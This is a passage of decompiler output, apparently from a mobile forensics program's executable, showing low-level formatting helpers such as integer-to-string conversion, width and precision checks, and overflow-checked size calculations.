      uVar5 = *puVar1;
      uVar6 = puVar1[1];
      *param_1 = '\f';
      *(undefined8 *)(param_1 + 8) = uVar5;
      *(undefined8 *)(param_1 + 0x10) = uVar6;
      return param_1;
    case 0xd:
      puVar1 = (undefined8 *)(lVar7 + uVar3 * 8);
      uVar5 = *puVar1;
      uVar6 = puVar1[1];
      *param_1 = '\r';
      *(undefined8 *)(param_1 + 8) = uVar5;
      *(undefined8 *)(param_1 + 0x10) = uVar6;
      return param_1;
    }
  }
  param_1[0] = '\0';
  param_1[1] = '\0';
  param_1[2] = '\0';
  param_1[3] = '\0';
  param_1[4] = '\0';
  param_1[5] = '\0';
  param_1[6] = '\0';
  param_1[7] = '\0';
  param_1[8] = '\0';
  param_1[9] = '\0';
  param_1[10] = '\0';
  param_1[0xb] = '\0';
  param_1[0xc] = '\0';
  param_1[0xd] = '\0';
  param_1[0xe] = '\0';
  param_1[0xf] = '\0';
  param_1[0x10] = '\0';
  param_1[0x11] = '\0';
  param_1[0x12] = '\0';
  param_1[0x13] = '\0';
  param_1[0x14] = '\0';
  param_1[0x15] = '\0';
  param_1[0x16] = '\0';
  param_1[0x17] = '\0';
  if (*param_1 != '\0') {
    return param_1;
  }
                    // WARNING: Subroutine does not return
  FUN_14043e170("Argument not found.");
}


/* [VA: 0x1404267d0 | MOBILeditForensic.exe.c:683027] */
void FUN_1404267d0(undefined8 *param_1)

{
  ulonglong uVar1;
  
  uVar1 = param_1[1];
  switch((uint)*param_1 & 0xff) {
  case 0:
                    // WARNING: Subroutine does not return
    FUN_14041e810();
  case 1:
    if ((int)uVar1 < 0) {
LAB_14042686b:
                    // WARNING: Subroutine does not return
      FUN_14043e170("Negative precision.");
    }
    uVar1 = (ulonglong)(int)uVar1;
    break;
  case 2:
    uVar1 = uVar1 & 0xffffffff;
    break;
  case 3:
    if ((longlong)uVar1 < 0) goto LAB_14042686b;
    break;
  case 4:
    break;
  case 5:
                    // WARNING: Subroutine does not return
    FUN_14041ee70();
  case 6:
                    // WARNING: Subroutine does not return
    FUN_14041d920();
  case 7:
                    // WARNING: Subroutine does not return
    FUN_14041de80();
  case 8:
                    // WARNING: Subroutine does not return
    FUN_14041e010();
  case 9:
                    // WARNING: Subroutine does not return
    FUN_14041e1a0();
  case 10:
                    // WARNING: Subroutine does not return
    FUN_14041e6b0();
  case 0xb:
                    // WARNING: Subroutine does not return
    FUN_14041e360();
  case 0xc:
                    // WARNING: Subroutine does not return
    FUN_14041e960();
  case 0xd:
                    // WARNING: Subroutine does not return
    FUN_14041e9a0();
  default:
                    // WARNING: Subroutine does not return
    _invalid_parameter_noinfo_noreturn();
  }
  if (0x7fffffff < uVar1) {
                    // WARNING: Subroutine does not return
    FUN_14043e170("Number is too big.");
  }
  return;
}


/* [VA: 0x140426960 | MOBILeditForensic.exe.c:683093] */
void FUN_140426960(undefined8 *param_1)

{
  ulonglong uVar1;
  
  uVar1 = param_1[1];
  switch((uint)*param_1 & 0xff) {
  case 0:
                    // WARNING: Subroutine does not return
    FUN_14041e830();
  case 1:
    if ((int)uVar1 < 0) {
LAB_1404269fb:
                    // WARNING: Subroutine does not return
      FUN_14043e170("Negative width.");
    }
    uVar1 = (ulonglong)(int)uVar1;
    break;
  case 2:
    uVar1 = uVar1 & 0xffffffff;
    break;
  case 3:
    if ((longlong)uVar1 < 0) goto LAB_1404269fb;
    break;
  case 4:
    break;
  case 5:
                    // WARNING: Subroutine does not return
    FUN_14041ee90();
  case 6:
                    // WARNING: Subroutine does not return
    FUN_14041d940();
  case 7:
                    // WARNING: Subroutine does not return
    FUN_14041dea0();
  case 8:
                    // WARNING: Subroutine does not return
    FUN_14041e030();
  case 9:
                    // WARNING: Subroutine does not return
    FUN_14041e1c0();
  case 10:
                    // WARNING: Subroutine does not return
    FUN_14041e6d0();
  case 0xb:
                    // WARNING: Subroutine does not return
    FUN_14041e380();
  case 0xc:
                    // WARNING: Subroutine does not return
    FUN_14041e980();
  case 0xd:
                    // WARNING: Subroutine does not return
    FUN_14041e9c0();
  default:
                    // WARNING: Subroutine does not return
    _invalid_parameter_noinfo_noreturn();
  }
  if (0x7fffffff < uVar1) {
                    // WARNING: Subroutine does not return
    FUN_14043e170("Number is too big.");
  }
  return;
}


/* [VA: 0x140426e20 | MOBILeditForensic.exe.c:683159] */
longlong FUN_140426e20(ulonglong param_1)

{
  if (param_1 < 0x1000000000000000) {
    return param_1 << 4;
  }
                    // WARNING: Subroutine does not return
  FUN_1400eab20();
}


/* [VA: 0x140426e50 | MOBILeditForensic.exe.c:683171] */
longlong FUN_140426e50(ulonglong param_1)

{
  if (param_1 < 0x666666666666667) {
    return param_1 * 0x28;
  }
                    // WARNING: Subroutine does not return
  FUN_1400eab20();
}


/* [VA: 0x140426e80 | MOBILeditForensic.exe.c:683183] */
longlong FUN_140426e80(ulonglong param_1)

{
  if (param_1 < 0x555555555555556) {
    return param_1 * 0x30;
  }
                    // WARNING: Subroutine does not return
  FUN_1400eab20();
}


/* [VA: 0x140426eb0 | MOBILeditForensic.exe.c:683195] */
longlong FUN_140426eb0(ulonglong param_1)

{
  if (param_1 < 0x2e8ba2e8ba2e8bb) {
    return param_1 * 0x58;
  }
                    // WARNING: Subroutine does not return
  FUN_1400eab20();
}


/* [VA: 0x140426ee0 | MOBILeditForensic.exe.c:683207] */
longlong FUN_140426ee0(ulonglong param_1)

{
  if (param_1 < 0x2aaaaaaaaaaaaab) {
    return param_1 * 0x60;
  }
                    // WARNING: Subroutine does not return
  FUN_1400eab20();
}


/* [VA: 0x140426f10 | MOBILeditForensic.exe.c:683219] */
longlong FUN_140426f10(ulonglong param_1)

{
  if (param_1 < 0x276276276276277) {
    return param_1 * 0x68;
  }
                    // WARNING: Subroutine does not return
  FUN_1400eab20();
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x140427200 | MOBILeditForensic.exe.c:683233] */
longlong *
FUN_140427200(longlong *param_1,void *param_2,longlong param_3,ulonglong param_4,int param_5)

{
  char cVar1;
  byte bVar2;
  byte bVar3;
  ulonglong uVar4;
  ulonglong uVar5;
  uint uVar6;
  size_t _Size;
  ulonglong *_Src;
  undefined1 auStack_38 [39];
  undefined1 local_11;
  ulonglong local_10;
  
  local_10 = DAT_143526600 ^ (ulonglong)auStack_38;
  uVar4 = param_4 & 0xff;
  _Src = &local_10;
  switch(param_5) {
  case 2:
    do {
      bVar2 = (byte)uVar4;
      _Src = (ulonglong *)((longlong)_Src + -1);
      bVar3 = bVar2 >> 1;
      uVar4 = (ulonglong)bVar3;
      *(byte *)_Src = (bVar2 & 1) + 0x30;
    } while (bVar3 != 0);
    break;
  case 3:
  case 5:
  case 6:
  case 7:
  case 9:
    do {
      uVar5 = uVar4 & 0xff;
      _Src = (ulonglong *)((longlong)_Src + -1);
      uVar4 = (longlong)uVar5 / (longlong)param_5 & 0xffffffff;
      *(char *)_Src = (char)((longlong)uVar5 % (longlong)param_5) + '0';
    } while ((char)uVar4 != '\0');
    break;
  case 4:
    do {
      bVar2 = (byte)uVar4;
      _Src = (ulonglong *)((longlong)_Src + -1);
      bVar3 = bVar2 >> 2;
      uVar4 = (ulonglong)bVar3;
      *(byte *)_Src = (bVar2 & 3) + 0x30;
    } while (bVar3 != 0);
    break;
  case 8:
    do {
      bVar2 = (byte)uVar4;
      _Src = (ulonglong *)((longlong)_Src + -1);
      bVar3 = bVar2 >> 3;
      uVar4 = (ulonglong)bVar3;
      *(byte *)_Src = (bVar2 & 7) + 0x30;
    } while (bVar3 != 0);
    break;
  case 10:
    do {
      _Src = (ulonglong *)((longlong)_Src + -1);
      uVar5 = uVar4 / 10;
      cVar1 = (char)uVar4;
      uVar4 = uVar4 / 10;
      *(char *)_Src = cVar1 + (char)uVar5 * -10 + '0';
    } while ((char)uVar4 != '\0');
    break;
  default:
    do {
      uVar5 = uVar4 & 0xff;
      _Src = (ulonglong *)((longlong)_Src + -1);
      uVar4 = (longlong)uVar5 / (longlong)param_5 & 0xffffffff;
      *(char *)_Src =
           "0123456789abcdefghijklmnopqrstuvwxyz"[(int)((longlong)uVar5 % (longlong)param_5)];
    } while ((char)uVar4 != '\0');
    break;
  case 0x10:
    do {
      _Src = (ulonglong *)((longlong)_Src + -1);
      uVar6 = (uint)uVar4;
      uVar4 = uVar4 >> 4;
      *(char *)_Src = "0123456789abcdefghijklmnopqrstuvwxyz"[uVar6 & 0xf];
    } while ((char)uVar4 != '\0');
    break;
  case 0x20:
    do {
      _Src = (ulonglong *)((longlong)_Src + -1);
      uVar6 = (uint)uVar4;
      uVar4 = uVar4 >> 5;
      *(char *)_Src = "0123456789abcdefghijklmnopqrstuvwxyz"[uVar6 & 0x1f];
    } while ((char)uVar4 != '\0');
  }
  _Size = (longlong)&local_10 - (longlong)_Src;
  if (param_3 - (longlong)param_2 < (longlong)_Size) {
    *param_1 = param_3;
    *(undefined4 *)(param_1 + 1) = 0x84;
  }
  else {
    memcpy(param_2,_Src,_Size);
    *(undefined4 *)(param_1 + 1) = 0;
    *param_1 = (longlong)param_2 + _Size;
  }
  return param_1;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x140427420 | MOBILeditForensic.exe.c:683343] */
undefined8 *
FUN_140427420(undefined8 *param_1,undefined1 *param_2,undefined1 *param_3,uint param_4,uint param_5)

{
  byte bVar1;
  uint uVar2;
  ulonglong uVar3;
  undefined1 *_Dst;
  size_t _Size;
  ulonglong *_Src;
  undefined1 auStack_58 [63];
  undefined1 local_19;
  ulonglong local_18 [2];
  
  local_18[0] = DAT_143526600 ^ (ulonglong)auStack_58;
  _Dst = param_2;
  if ((int)param_4 < 0) {
    if (param_2 == param_3) {
      *param_1 = param_3;
      *(undefined4 *)(param_1 + 1) = 0x84;
      return param_1;
    }
    _Dst = param_2 + 1;
    *param_2 = 0x2d;
    param_4 = -param_4;
  }
  _Src = local_18;
  switch(param_5) {
  case 2:
    do {
      _Src = (ulonglong *)((longlong)_Src + -1);
      bVar1 = (byte)param_4;
      param_4 = param_4 >> 1;
      *(byte *)_Src = (bVar1 & 1) + 0x30;
    } while (param_4 != 0);
    break;
  case 3:
  case 5:
  case 6:
  case 7:
  case 9:
    do {
      uVar2 = param_4 / param_5;
      _Src = (ulonglong *)((longlong)_Src + -1);
      *(char *)_Src = (char)(param_4 % param_5) + '0';
      param_4 = uVar2;
    } while (uVar2 != 0);
    break;
  case 4:
    do {
      _Src = (ulonglong *)((longlong)_Src + -1);
      *(byte *)_Src = ((byte)param_4 & 3) + 0x30;
      uVar2 = param_4 >> 2;
      param_4 = param_4 >> 2;
    } while (uVar2 != 0);
    break;
  case 8:
    do {
      _Src = (ulonglong *)((longlong)_Src + -1);
      *(byte *)_Src = ((byte)param_4 & 7) + 0x30;
      uVar2 = param_4 >> 3;
      param_4 = param_4 >> 3;
    } while (uVar2 != 0);
    break;
  case 10:
    do {
      _Src = (ulonglong *)((longlong)_Src + -1);
      *(char *)_Src = (char)param_4 + (char)((ulonglong)param_4 / 10) * -10 + '0';
      param_4 = (uint)((ulonglong)param_4 / 10);
    } while (param_4 != 0);
    break;
  default:
    do {
      uVar3 = (ulonglong)param_4;
      param_4 = param_4 / param_5;
      _Src = (ulonglong *)((longlong)_Src + -1);
      *(char *)_Src = "0123456789abcdefghijklmnopqrstuvwxyz"[uVar3 % (ulonglong)param_5];
    } while (param_4 != 0);
    break;
  case 0x10:
    do {
      _Src = (ulonglong *)((longlong)_Src + -1);
      *(char *)_Src = "0123456789abcdefghijklmnopqrstuvwxyz"[param_4 & 0xf];
      uVar2 = param_4 >> 4;
      param_4 = param_4 >> 4;
    } while (uVar2 != 0);
    break;
  case 0x20:
    do {
      _Src = (ulonglong *)((longlong)_Src + -1);
      *(char *)_Src = "0123456789abcdefghijklmnopqrstuvwxyz"[param_4 & 0x1f];
      uVar2 = param_4 >> 5;
      param_4 = param_4 >> 5;
    } while (uVar2 != 0);
  }
  _Size = (longlong)local_18 - (longlong)_Src;
  if ((longlong)param_3 - (longlong)_Dst < (longlong)_Size) {
    *param_1 = param_3;
    *(undefined4 *)(param_1 + 1) = 0x84;
  }
  else {
    memcpy(_Dst,_Src,_Size);
    *(undefined4 *)(param_1 + 1) = 0;
    *param_1 = _Dst + _Size;
  }
  return param_1;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x140427650 | MOBILeditForensic.exe.c:683455] */
longlong *
FUN_140427650(longlong *param_1,void *param_2,longlong param_3,ulonglong param_4,uint param_5)

{
  ulonglong uVar1;
  size_t _Size;
  byte bVar2;
  uint uVar3;
  uint uVar4;
  ulonglong *_Src;
  undefined1 auStack_58 [63];
  undefined1 local_19;
  ulonglong local_18 [2];
  
  local_18[0] = DAT_143526600 ^ (ulonglong)auStack_58;
  _Src = local_18;
  switch(param_5) {
  case 2:
    do {
      bVar2 = (byte)param_4;
      _Src = (ulonglong *)((longlong)_Src + -1);
      uVar3 = (uint)param_4 >> 1;
      param_4 = (ulonglong)uVar3;
      *(byte *)_Src = (bVar2 & 1) + 0x30;
    } while (uVar3 != 0);
    break;
  case 3:
  case 5:
  case 6:
  case 7:
  case 9:
    do {
      uVar1 = param_4 & 0xffffffff;
      param_4 = uVar1 / param_5;
      _Src = (ulonglong *)((longlong)_Src + -1);
      *(char *)_Src = (char)(uVar1 % (ulonglong)param_5) + '0';
    } while ((int)param_4 != 0);
    break;
  case 4:
    do {
      bVar2 = (byte)param_4;
      _Src = (ulonglong *)((longlong)_Src + -1);
      param_4 = param_4 >> 2 & 0x3fffffff;
      *(byte *)_Src = (bVar2 & 3) + 0x30;
    } while ((int)param_4 != 0);
    break;
  case 8:
    do {
      bVar2 = (byte)param_4;
      _Src = (ulonglong *)((longlong)_Src + -1);
      param_4 = param_4 >> 3 & 0x1fffffff;
      *(byte *)_Src = (bVar2 & 7) + 0x30;
    } while ((int)param_4 != 0);
    break;
  case 10:
    do {
      _Src = (ulonglong *)((longlong)_Src + -1);
      uVar1 = (param_4 & 0xffffffff) / 10;
      *(char *)_Src = (char)param_4 + (char)uVar1 * -10 + '0';
      param_4 = uVar1;
    } while ((int)uVar1 != 0);
    break;
  default:
    do {
      uVar1 = param_4 & 0xffffffff;
      param_4 = uVar1 / param_5;
      _Src = (ulonglong *)((longlong)_Src + -1);
      *(char *)_Src = "0123456789abcdefghijklmnopqrstuvwxyz"[uVar1 % (ulonglong)param_5];
    } while ((int)param_4 != 0);
    break;
  case 0x10:
    do {
      uVar3 = (uint)param_4;
      _Src = (ulonglong *)((longlong)_Src + -1);
      uVar4 = uVar3 >> 4;
      param_4 = (ulonglong)uVar4;
      *(char *)_Src = "0123456789abcdefghijklmnopqrstuvwxyz"[uVar3 & 0xf];
    } while (uVar4 != 0);
    break;
  case 0x20:
    do {
      uVar3 = (uint)param_4;
      _Src = (ulonglong *)((longlong)_Src + -1);
      uVar4 = uVar3 >> 5;
      param_4 = (ulonglong)uVar4;
      *(char *)_Src = "0123456789abcdefghijklmnopqrstuvwxyz"[uVar3 & 0x1f];
    } while (uVar4 != 0);
  }
  _Size = (longlong)local_18 - (longlong)_Src;
  if (param_3 - (longlong)param_2 < (longlong)_Size) {
    *param_1 = param_3;
    *(undefined4 *)(param_1 + 1) = 0x84;
  }
  else {
    memcpy(param_2,_Src,_Size);
    *(undefined4 *)(param_1 + 1) = 0;
    *param_1 = (longlong)param_2 + _Size;
  }
  return param_1;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x140427860 | MOBILeditForensic.exe.c:683560] */
undefined8 *
FUN_140427860(undefined8 *param_1,undefined1 *param_2,undefined1 *param_3,ulonglong param_4,
             int param_5)

{
  uint uVar1;
  ulonglong uVar2;
  ulonglong uVar3;
  undefined1 *_Dst;
  size_t _Size;
  byte bVar4;
  ulonglong *_Src;
  undefined1 auStack_78 [95];
  undefined1 local_19;
  ulonglong local_18 [2];
  
  local_18[0] = DAT_143526600 ^ (ulonglong)auStack_78;
  _Dst = param_2;
  if ((longlong)param_4 < 0) {
    if (param_2 == param_3) {
      *param_1 = param_3;
      *(undefined4 *)(param_1 + 1) = 0x84;
      return param_1;
    }
    _Dst = param_2 + 1;
    *param_2 = 0x2d;
    param_4 = -param_4;
  }
  uVar3 = (ulonglong)param_5;
  _Src = local_18;
  switch(param_5) {
  case 2:
    do {
      bVar4 = (byte)param_4;
      _Src = (ulonglong *)((longlong)_Src + -1);
      param_4 = param_4 >> 1;
      *(byte *)_Src = (bVar4 & 1) + 0x30;
    } while (param_4 != 0);
    break;
  case 3:
  case 5:
  case 6:
  case 7:
  case 9:
    do {
      uVar2 = param_4 / uVar3;
      _Src = (ulonglong *)((longlong)_Src + -1);
      *(char *)_Src = (char)(param_4 % uVar3) + '0';
      param_4 = uVar2;
    } while (uVar2 != 0);
    break;
  case 4:
    do {
      bVar4 = (byte)param_4;
      _Src = (ulonglong *)((longlong)_Src + -1);
      param_4 = param_4 >> 2;
      *(byte *)_Src = (bVar4 & 3) + 0x30;
    } while (param_4 != 0);
    break;
  case 8:
    do {
      bVar4 = (byte)param_4;
      _Src = (ulonglong *)((longlong)_Src + -1);
      param_4 = param_4 >> 3;
      *(byte *)_Src = (bVar4 & 7) + 0x30;
    } while (param_4 != 0);
    break;
  case 10:
    do {
      _Src = (ulonglong *)((longlong)_Src + -1);
      uVar3 = param_4 / 10;
      *(char *)_Src = (char)param_4 + (char)uVar3 * -10 + '0';
      param_4 = uVar3;
    } while (uVar3 != 0);
    break;
  default:
    do {
      uVar2 = param_4 / uVar3;
      _Src = (ulonglong *)((longlong)_Src + -1);
      *(char *)_Src = "0123456789abcdefghijklmnopqrstuvwxyz"[param_4 % uVar3];
      param_4 = uVar2;
    } while (uVar2 != 0);
    break;
  case 0x10:
    do {
      _Src = (ulonglong *)((longlong)_Src + -1);
      uVar1 = (uint)param_4;
      param_4 = param_4 >> 4;
      *(char *)_Src = "0123456789abcdefghijklmnopqrstuvwxyz"[uVar1 & 0xf];
    } while (param_4 != 0);
    break;
  case 0x20:
    do {
      _Src = (ulonglong *)((longlong)_Src + -1);
      uVar1 = (uint)param_4;
      param_4 = param_4 >> 5;
      *(char *)_Src = "0123456789abcdefghijklmnopqrstuvwxyz"[uVar1 & 0x1f];
    } while (param_4 != 0);
  }
  _Size = (longlong)local_18 - (longlong)_Src;
  if ((longlong)param_3 - (longlong)_Dst < (longlong)_Size) {
    *param_1 = param_3;
    *(undefined4 *)(param_1 + 1) = 0x84;
  }
  else {
    memcpy(_Dst,_Src,_Size);
    *(undefined4 *)(param_1 + 1) = 0;
    *param_1 = _Dst + _Size;
  }
  return param_1;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x140427ab0 | MOBILeditForensic.exe.c:683676] */
longlong *
FUN_140427ab0(longlong *param_1,void *param_2,longlong param_3,ulonglong param_4,int param_5)

{
  uint uVar1;
  ulonglong uVar2;
  size_t _Size;
  byte bVar3;
  ulonglong *_Src;
  ulonglong uVar4;
  undefined1 auStack_78 [95];
  undefined1 local_19;
  ulonglong local_18 [2];
  
  local_18[0] = DAT_143526600 ^ (ulonglong)auStack_78;
  uVar4 = (ulonglong)param_5;
  _Src = local_18;
  switch(param_5) {
  case 2:
    do {
      bVar3 = (byte)param_4;
      _Src = (ulonglong *)((longlong)_Src + -1);
      param_4 = param_4 >> 1;
      *(byte *)_Src = (bVar3 & 1) + 0x30;
    } while (param_4 != 0);
    break;
  case 3:
  case 5:
  case 6:
  case 7:
  case 9:
    do {
      uVar2 = param_4 / uVar4;
      _Src = (ulonglong *)((longlong)_Src + -1);
      *(char *)_Src = (char)(param_4 % uVar4) + '0';
      param_4 = uVar2;
    } while (uVar2 != 0);
    break;
  case 4:
    do {
      bVar3 = (byte)param_4;
      _Src = (ulonglong *)((longlong)_Src + -1);
      param_4 = param_4 >> 2;
      *(byte *)_Src = (bVar3 & 3) + 0x30;
    } while (param_4 != 0);
    break;
  case 8:
    do {
      bVar3 = (byte)param_4;
      _Src = (ulonglong *)((longlong)_Src + -1);
      param_4 = param_4 >> 3;
      *(byte *)_Src = (bVar3 & 7) + 0x30;
    } while (param_4 != 0);
    break;
  case 10:
    do {
      _Src = (ulonglong *)((longlong)_Src + -1);
      uVar4 = param_4 / 10;
      *(char *)_Src = (char)param_4 + (char)uVar4 * -10 + '0';
      param_4 = uVar4;
    } while (uVar4 != 0);
    break;
  default:
    do {
      uVar2 = param_4 / uVar4;
      _Src = (ulonglong *)((longlong)_Src + -1);
      *(char *)_Src = "0123456789abcdefghijklmnopqrstuvwxyz"[param_4 % uVar4];
      param_4 = uVar2;
    } while (uVar2 != 0);
    break;
  case 0x10:
    do {
      _Src = (ulonglong *)((longlong)_Src + -1);
      uVar1 = (uint)param_4;
      param_4 = param_4 >> 4;
      *(char *)_Src = "0123456789abcdefghijklmnopqrstuvwxyz"[uVar1 & 0xf];
    } while (param_4 != 0);
    break;
  case 0x20:
    do {
      _Src = (ulonglong *)((longlong)_Src + -1);
      uVar1 = (uint)param_4;
      param_4 = param_4 >> 5;
      *(char *)_Src = "0123456789abcdefghijklmnopqrstuvwxyz"[uVar1 & 0x1f];
    } while (param_4 != 0);
  }
  _Size = (longlong)local_18 - (longlong)_Src;
  if (param_3 - (longlong)param_2 < (longlong)_Size) {
    *param_1 = param_3;
    *(undefined4 *)(param_1 + 1) = 0x84;
  }
  else {
    memcpy(param_2,_Src,_Size);
    *(undefined4 *)(param_1 + 1) = 0;
    *param_1 = (longlong)param_2 + _Size;
  }
  return param_1;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x140427cd0 | MOBILeditForensic.exe.c:683779] */
undefined8 * FUN_140427cd0(undefined8 *param_1,ulonglong param_2)

{
  ulonglong uVar1;
  ulonglong uVar2;
  char *pcVar3;
  undefined1 auStack_58 [40];
  undefined8 *local_30;
  char local_15 [5];
  ulonglong local_10;
  char *pcVar4;
  
  local_10 = DAT_143526600 ^ (ulonglong)auStack_58;
  pcVar3 = local_15 + 2;
  if ((longlong)param_2 < 0) {
    uVar2 = -param_2;
    do {
      pcVar4 = pcVar3;
      pcVar3 = pcVar4 + -1;
      uVar1 = uVar2 / 10;
      *pcVar3 = (char)uVar2 + (char)uVar1 * -10 + '0';
      uVar2 = uVar1;
    } while (uVar1 != 0);
    pcVar3 = pcVar4 + -2;
    *pcVar3 = '-';
  }
  else {
    do {
      pcVar3 = pcVar3 + -1;
      uVar2 = param_2 / 10;
      *pcVar3 = (char)param_2 + (char)uVar2 * -10 + '0';
      param_2 = uVar2;
    } while (uVar2 != 0);
  }
  local_30 = param_1;
  FUN_14041c8a0(param_1,pcVar3,local_15 + 2);
  return param_1;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x140427de0 | MOBILeditForensic.exe.c:683822] */
longlong * FUN_140427de0(longlong *param_1,char *param_2,longlong param_3,uint param_4,uint param_5)

{
  undefined1 auVar1 [16];
  sbyte sVar2;
  ulonglong uVar3;
  uint uVar4;
  longlong lVar5;
  uint uVar6;
  ulonglong uVar8;
  char *pcVar9;
  int iVar10;
  uint *puVar11;
  uint uVar12;
  uint uVar13;
  undefined1 auStack_78 [32];
  uint local_58 [8];
  ulonglong local_38;
  ulonglong uVar7;
  
  local_38 = DAT_143526600 ^ (ulonglong)auStack_78;
  uVar12 = param_5 + 0x37 >> 5;
  uVar13 = uVar12 - 1;
  uVar8 = (ulonglong)uVar13;
  sVar2 = (sbyte)(param_5 & 0x1f);
  uVar4 = param_4 << sVar2;
  local_58[0] = 0;
  local_58[1] = 0;
  local_58[2] = 0;
  local_58[3] = 0;
  if (8 < (param_5 & 0x1f)) {
    local_58[uVar12 - 2] = uVar4;
    uVar4 = param_4 >> (0x20U - sVar2 & 0x1f);
  }
  iVar10 = 0;
  local_58[uVar8] = uVar4;
  if (uVar13 != 0) {
    puVar11 = local_58 + 4;
    do {
      uVar4 = local_58[uVar8];
      local_58[uVar8] = uVar4 / 1000000000;
      uVar12 = uVar4 % 1000000000;
      uVar7 = uVar8;
      do {
        uVar6 = (int)uVar7 - 1;
        uVar7 = (ulonglong)uVar6;
        uVar13 = local_58[uVar7];
        uVar3 = CONCAT44(uVar12,uVar13);
        auVar1._8_8_ = 0;
        auVar1._0_8_ = uVar3;
        lVar5 = SUB168(ZEXT816(0x12e0be826d694b2f) * auVar1,8);
        uVar12 = (uint)((uVar3 - lVar5 >> 1) + lVar5 >> 0x1d);
        local_58[uVar7] = uVar12;
        uVar12 = uVar13 + uVar12 * -1000000000;
      } while (uVar6 != 0);
      *puVar11 = uVar12;
      iVar10 = iVar10 + 1;
      puVar11 = puVar11 + 1;
    } while ((uVar4 / 1000000000 != 0) ||
            (uVar4 = (int)uVar8 - 1, uVar8 = (ulonglong)uVar4, uVar4 != 0));
  }
  uVar4 = local_58[0];
  if (local_58[0] < 1000000000) {
    uVar12 = FUN_14043fa10(local_58[0]);
    uVar8 = (ulonglong)uVar12;
  }
  else {
    uVar8 = 10;
  }
  if (param_3 - (longlong)param_2 < (longlong)(ulonglong)((uint)uVar8 + iVar10 * 9)) {
    *param_1 = param_3;
    *(undefined4 *)(param_1 + 1) = 0x84;
  }
  else {
    FUN_14042e350((uint)uVar8,uVar4,param_2);
    pcVar9 = param_2 + uVar8;
    lVar5 = (longlong)(iVar10 + -1);
    if (-1 < iVar10 + -1) {
      do {
        FUN_14042e460(local_58[lVar5 + 4],pcVar9);
        pcVar9 = pcVar9 + 9;
        lVar5 = lVar5 + -1;
      } while (-1 < lVar5);
    }
    *param_1 = (longlong)pcVar9;
    *(undefined4 *)(param_1 + 1) = 0;
  }
  return param_1;
}


/* [VA: 0x140427fc0 | MOBILeditForensic.exe.c:683914] */
ulonglong FUN_140427fc0(undefined8 param_1,longlong param_2,uint *param_3)

{
  uint uVar1;
  longlong lVar2;
  undefined4 uVar3;
  ulonglong in_RAX;
  undefined4 extraout_var;
  
  if (*(char *)(param_2 + 0x19) == '\0') {
    uVar1 = *param_3;
    if (uVar1 == *(uint *)(param_2 + 0x20)) {
      lVar2 = *(longlong *)(param_3 + 2);
      if (lVar2 == *(longlong *)(param_2 + 0x28)) {
        uVar3 = FUN_14041eed0((undefined8 *)(param_3 + 4),(undefined8 *)(param_2 + 0x30));
        in_RAX = CONCAT71((int7)(CONCAT44(extraout_var,uVar3) >> 8),(byte)uVar3 >> 7);
      }
      else {
        in_RAX = CONCAT71((int7)((ulonglong)lVar2 >> 8),lVar2 < *(longlong *)(param_2 + 0x28));
      }
    }
    else {
      in_RAX = (ulonglong)CONCAT31((int3)(uVar1 >> 8),uVar1 < *(uint *)(param_2 + 0x20));
    }
    if ((char)in_RAX == '\0') {
      return CONCAT71((int7)(in_RAX >> 8),1);
    }
  }
  return in_RAX & 0xffffffffffffff00;
}


/* [VA: 0x140428010 | MOBILeditForensic.exe.c:683947] */
undefined4 FUN_140428010(undefined8 param_1,longlong param_2,undefined8 *param_3)

{
  uint in_EAX;
  
  if (*(char *)(param_2 + 0x19) == '\0') {
    in_EAX = FUN_14041eed0(param_3,(undefined8 *)(param_2 + 0x20));
    if (-1 < (char)in_EAX) {
      return CONCAT31((int3)(in_EAX >> 8),1);
    }
  }
  return in_EAX & 0xffffff00;
}


/* [VA: 0x140428080 | MOBILeditForensic.exe.c:683963] */
byte * FUN_140428080(undefined8 *param_1,int *param_2)

{
  int iVar1;
  uint uVar2;
  longlong *plVar3;
  undefined4 *puVar4;
  uint *puVar5;
  ulonglong uVar6;
  int iVar7;
  int iVar8;
  byte *pbVar9;
  ulonglong uVar10;
  longlong local_58 [2];
  byte *local_48;
  byte *local_40;
  longlong local_38;
  uint local_30 [2];
  undefined1 local_28;
  
  local_48 = (byte *)*param_1;
  iVar1 = *param_2;
  pbVar9 = local_48 + param_1[1];
  local_38 = 0;
  local_30[0] = 0;
  local_40 = pbVar9;
  if (local_48 != pbVar9) {
    plVar3 = FUN_14043b2c0(local_58,local_48,pbVar9,local_30);
    local_38 = *plVar3;
  }
  local_28 = 0;
  iVar8 = 0;
  iVar7 = 0;
  if (local_48 == local_40) {
LAB_1404281cf:
    *param_2 = iVar8;
    return local_48;
  }
  do {
    iVar8 = iVar7;
    if ((iVar8 == iVar1) && (-1 < iVar1)) goto LAB_1404281cf;
    if (local_30[0] < 0x25fd) {
      uVar2 = 1;
      puVar5 = &DAT_141cef720;
      do {
        if (local_30[0] < *puVar5) goto LAB_140428197;
        uVar2 = uVar2 ^ 3;
        puVar5 = puVar5 + 1;
      } while (puVar5 != (uint *)&DAT_141cefa48);
      uVar2 = 1;
    }
    else {
      puVar4 = &DAT_141cef720;
      uVar10 = 0xca;
      do {
        uVar6 = uVar10 >> 1;
        if ((uint)puVar4[uVar6] <= local_30[0]) {
          puVar4 = puVar4 + uVar6 + 1;
          uVar6 = uVar10 + (-1 - uVar6);
        }
        uVar10 = uVar6;
      } while (0 < (longlong)uVar6);
      uVar2 = ((uint)((longlong)(puVar4 + -0x5073bdc8) >> 2) & 1) + 1;
    }
LAB_140428197:
    if ((int)(0x7fffffff - uVar2) < iVar8) {
      if (iVar1 < 0) {
        *param_2 = 0x7fffffff;
        return pbVar9;
      }
      goto LAB_1404281cf;
    }
    iVar7 = iVar8 + uVar2;
    if (((iVar1 < iVar7) && (-1 < iVar1)) ||
       (FUN_140437a80((longlong *)&local_48), iVar8 = iVar7, local_48 == local_40))
    goto LAB_1404281cf;
  } while( true );
}


/* [VA: 0x140428280 | MOBILeditForensic.exe.c:684044] */
void FUN_140428280(longlong *param_1)

{
  ulonglong uVar1;
  undefined4 uVar2;
  undefined8 local_48;
  undefined8 uStack_40;
  undefined8 local_38;
  undefined8 local_28;
